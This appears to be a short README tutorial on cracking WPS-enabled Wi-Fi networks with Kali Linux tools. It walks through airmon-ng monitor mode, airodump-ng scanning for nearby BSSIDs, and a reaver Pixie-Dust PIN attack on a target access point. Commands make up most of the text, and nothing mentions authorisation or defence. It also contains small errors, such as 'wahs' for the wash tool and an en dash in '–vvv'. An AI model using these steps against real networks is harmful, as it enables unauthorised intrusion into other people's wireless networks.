# Hacking-Wifi-with-Reaver-in-Kali-Linux

First, we should set up our Wireless device in Monitoring mode.

Code:
airmon-ng start wlan0

You should notice for the device is set up in the Monitor mode wlan0mon.

Code:
airodump-ng wlan0mon

Now we can see the BSSID of the devices that near to us and you can also use wahs -i wlan0mon to display all WPS enabled WiFi networks.
We have gathered all the required information, now time to attack from Reaver.

Code:
reaver -i wlan0mon -b BSSID –vvv -K 1

Ex: reaver -i wlan0mon -b BC:EF:19:17:0A:4C –vvv -K 1
Where:
-i Indicates interface
-b BSSID of the target AP
-v verbose
-K Run pixiewps

It will go on scanning with all WPS pin available.
If it finds a matching PIN it will go and be exploiting it.
